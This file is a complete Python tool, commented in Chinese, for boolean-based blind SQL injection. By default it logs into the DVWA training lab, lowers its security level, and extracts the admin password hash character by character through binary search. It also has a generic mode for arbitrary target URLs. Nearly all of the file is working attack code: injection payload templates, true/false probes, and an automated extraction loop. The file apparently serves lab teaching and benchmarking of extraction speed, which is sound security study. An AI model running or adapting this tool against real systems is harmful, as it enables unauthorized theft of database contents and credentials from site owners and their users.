#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
blind_sqli.py —— 布尔盲注提取器（二分查找 vs 线性扫描，用来量化"36 次压到 6 次"）

只依赖标准库，不需要 pip install。

设计上刻意做成"结论可验证"：
  1. 先发一对 sanity 探针（真/假各一次），确认判定信号存在，否则直接报错退出；
  2. 每取一个字符都做二分，打印实际请求数；
  3. 顶部有一个 --expect 参数，取出结果后自动比对，用来证明"抓对了"。

DVWA 用法（默认就是它）：
  python blind_sqli.py --url http://192.168.56.101/dvwa \
      --user admin --pass password \
      --expr "(SELECT password FROM users WHERE user='admin')" \
      --expect 5f4dcc3b5aa765d61d8327deb882cf99

通用目标用法：
  python blind_sqli.py --url "http://target/item?id=1&Submit=Submit" \
      --true-marker "exists" --false-marker "MISSING" \
      --expr "(SELECT password FROM users LIMIT 1)" --max-len 32
"""

import argparse
import base64
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

UA = "Mozilla/5.0 (lab; blind_sqli.py)"

DEFAULT_CHARSET = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"


class Session:
    """带 Cookie 的极简 HTTP 会话（标准库实现，不依赖 requests）。"""

    def __init__(self, timeout=10.0, proxy=None):
        self.timeout = timeout
        self.jar = CookieJar()
        handlers = [urllib.request.HTTPCookieProcessor(self.jar)]
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        self.opener = urllib.request.build_opener(*handlers)
        self.opener.addheaders = [("User-Agent", UA)]

    def get(self, url):
        try:
            with self.opener.open(url, timeout=self.timeout) as r:
                return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
        except urllib.error.HTTPError as e:                      # 404 是"假"分支，必须当成正常响应
            return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)

    def post(self, url, data):
        body = urllib.parse.urlencode(data).encode()
        req = urllib.request.Request(url, data=body, method="POST")
        try:
            with self.opener.open(req, timeout=self.timeout) as r:
                return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)


class BlindExtractor:
    def __init__(self, session, url, param, payload_tmpl, needle, neg_needle,
                 expr, delay=0.0, mode="binary", charset=DEFAULT_CHARSET, debug=False):
        self.s = session
        self.url = url
        self.param = param
        self.tmpl = payload_tmpl
        self.needle = needle
        self.neg_needle = neg_needle
        self.expr = expr
        self.delay = delay
        self.mode = mode
        self.charset = "".join(sorted(set(charset), key=ord))
        self.debug = debug
        self.requests = 0

    # ---------- 单次判定 ----------
    def truth(self, payload, label=""):
        query = urllib.parse.urlencode({self.param: payload, "Submit": "Submit"})
        sep = "&" if "?" in self.url else "?"
        url = f"{self.url}{sep}{query}"
        status, body, _ = self.s.get(url)
        self.requests += 1
        if self.delay:
            time.sleep(self.delay)

        if self.needle and self.neg_needle:
            if self.needle in body:
                ok = True
            elif self.neg_needle in body:
                ok = False
            else:                       # 两种标记都没有：说明页面结构变了，别静默当成 False
                raise RuntimeError(f"[{label}] 响应里既没有真标记也没有假标记，检查 --true-marker/--false-marker\n"
                                   f"HTTP {status}\n{body[:400]}")
        else:                            # 没有给标记时退化成按状态码判定（DVWA 假分支返回 404）
            ok = (status == 200)
        if self.debug:
            print(f"    [{label}] {status} -> {'TRUE' if ok else 'FALSE'}  payload={payload[:90]}", file=sys.stderr)
        return ok

    def _payload_at(self, pos, cmp_op, value):
        return self.tmpl.format(expr=self.expr, pos=pos, op=cmp_op, value=value, id="1")

    # ---------- 取一个字符 ----------
    def char_at(self, pos, min_ord, max_ord):
        if self.mode == "linear":
            for ch in self.charset:
                if self.truth(self._payload_at(pos, "=", ord(ch)), f"p{pos} linear {ch}"):
                    return ch
            return None
        # 二分：在 [min_ord, max_ord] 上找最小的 c 使 ascii(c) >= 实际值
        lo, hi = min_ord, max_ord + 1
        while lo < hi:
            mid = (lo + hi) // 2
            if self.truth(self._payload_at(pos, ">", mid), f"p{pos} >{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo > max_ord or chr(lo) not in self.charset:
            return None
        # 二次确认：二分在"字符不在字典里"时会收敛到邻近值，必须做一次等值验证
        if self.truth(self._payload_at(pos, "=", lo), f"p{pos} verify"):
            return chr(lo)
        return None

    # ---------- 主流程 ----------
    def extract(self, max_len):
        orders = [ord(c) for c in self.charset]
        min_ord, max_ord = min(orders), max(orders)

        print(f"[*] 字符集 {len(self.charset)} 个 · 模式 {self.mode} · 目标 {max_len} 字符")
        print(f"[*] 表达式 {self.expr}")

        out, started = "", time.time()
        for pos in range(1, max_len + 1):
            t0 = time.time()
            ch = self.char_at(pos, min_ord, max_ord)
            if ch is None or ch == "\x00":
                print(f"[+] 第 {pos} 位为空，字符串结束")
                break
            out += ch
            print(f"[+] pos {pos:>2}: {ch!r}  累计 {out}  ({time.time()-t0:.1f}s, 总请求 {self.requests})")
        return out, time.time() - started


def dvwa_login(sess, base, user, password):
    """DVWA 登录：先取 user_token，再提交；顺便把安全等级压到 low。"""
    base = base.rstrip("/")
    status, body, _ = sess.get(f"{base}/login.php")
    m = re.search(r'name=["\']user_token["\']\s+value=["\']([0-9a-f]+)["\']', body)
    if not m:
        raise SystemExit("[-] 登录页里没找到 user_token，确认 --url 指向 DVWA 根目录")
    token = m.group(1)

    status, body, _ = sess.post(f"{base}/login.php", {
        "username": user, "password": password, "Login": "Login", "user_token": token,
    })
    if "login.php" in body and "You have logged in" not in body and "logout" not in body.lower():
        raise SystemExit("[-] 登录失败：检查账号密码")

    # 改安全等级（low 才有 GET + 直接拼接）
    status, body, _ = sess.get(f"{base}/security.php")
    m = re.search(r'name=["\']user_token["\']\s+value=["\']([0-9a-f]+)["\']', body)
    if m:
        sess.post(f"{base}/security.php", {
            "security": "low", "seclev_submit": "Submit", "user_token": m.group(1),
        })
        print("[*] 已把 DVWA 安全等级设为 low")
    return f"{base}/vulnerabilities/sqli_blind/"


def main():
    p = argparse.ArgumentParser(description="布尔盲注提取器（二分 vs 线性）")
    src = p.add_argument_group("目标")
    src.add_argument("--url", help="DVWA 根目录（如 http://192.168.56.101/dvwa）或完整注入 URL")
    src.add_argument("--dvwa", action="store_true", default=None,
                     help="强制按 DVWA 模式登录（默认 --url 里含 /dvwa 就自动开）")
    src.add_argument("--user", default="admin")
    src.add_argument("--pass", dest="password", default="password")
    src.add_argument("--param", default="id", help="注入参数名（默认 id）")
    src.add_argument("--true-marker", default="User ID exists in the database.")
    src.add_argument("--false-marker", default="User ID is MISSING from the database.")
    src.add_argument("--sec", action="store_true",
                     help="DVWA 模式下顺便把安全等级改成 low（默认已做）")

    pay = p.add_argument_group("payload")
    pay.add_argument("--expr", required=True, help="要窃取的 SQL 表达式，如 (SELECT password FROM users WHERE user='admin')")
    pay.add_argument("--payload", default="1' AND ASCII(SUBSTRING(({expr}),{pos},1)){op}{value}-- -",
                     help="payload 模板，占位符 {expr} {pos} {op} {value}")
    pay.add_argument("--charset", default=DEFAULT_CHARSET, help="候选字符集")
    pay.add_argument("--max-len", type=int, default=32)

    run = p.add_argument_group("运行")
    run.add_argument("--mode", choices=("binary", "linear"), default="binary")
    run.add_argument("--delay", type=float, default=0.0, help="每次请求后的间隔秒数")
    run.add_argument("--timeout", type=float, default=10.0)
    run.add_argument("--proxy", help="如 http://127.0.0.1:8080")
    run.add_argument("--sanity-true", default="1' AND '1'='1'-- -",
                     help="sanity 探针（恒真），用来证明注入通道存在")
    run.add_argument("--sanity-false", default="1' AND '1'='2'-- -",
                     help="sanity 探针（恒假）")
    run.add_argument("--expect", help="期望结果，取出后自动比对")
    run.add_argument("--json", action="store_true", help="把结果打成 JSON")
    run.add_argument("--debug", action="store_true")
    a = p.parse_args()

    if not a.url:
        p.error("--url 必填")

    sess = Session(timeout=a.timeout, proxy=a.proxy)
    url = a.url
    is_dvwa = a.dvwa if a.dvwa is not None else ("/dvwa" in url)
    if is_dvwa:
        url = dvwa_login(sess, url, a.user, a.password)

    ex = BlindExtractor(sess, url, a.param, a.payload, a.true_marker, a.false_marker,
                        expr=a.expr, delay=a.delay, mode=a.mode, charset=a.charset, debug=a.debug)

    # sanity：先证明信号存在，再开始烧请求
    t = ex.truth(a.sanity_true, "sanity-true")
    f = ex.truth(a.sanity_false, "sanity-false")
    if not t or f:
        raise SystemExit(f"[-] sanity 失败：真={t} 假={f}。这个点可能不是布尔盲注，或判定标记不对")
    print("[*] sanity 通过：真/假信号稳定\n")

    started = time.time()
    result, elapsed = ex.extract(a.max_len)
    total = time.time() - started

    per_char = (ex.requests - 2) / max(len(result), 1)
    if not a.json:
        print()
        print(f"[=] 结果: {result}")
        print(f"[=] 请求总数 {ex.requests}（含 2 次 sanity）· 耗时 {total:.1f}s · 平均 {per_char:.1f} 请求/字符")
        if a.mode == "binary":
            print(f"[=] 线性扫描理论上要 {len(result) * len(ex.charset)} 次请求，"
                  f"二分实际 {ex.requests - 2} 次，压缩 {len(result) * len(ex.charset) / max(ex.requests - 2, 1):.1f} 倍")
    else:
        print(json.dumps({"result": result, "requests": ex.requests, "elapsed": round(total, 2),
                          "mode": a.mode, "charset_size": len(ex.charset)},
                         ensure_ascii=False, indent=2))

    if a.expect:
        if result.strip() == a.expect.strip():
            print(f"[✓] 与 --expect 一致：{a.expect}")
        else:
            print(f"[✗] 与 --expect 不一致：期望 {a.expect}，实际 {result}")
            return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
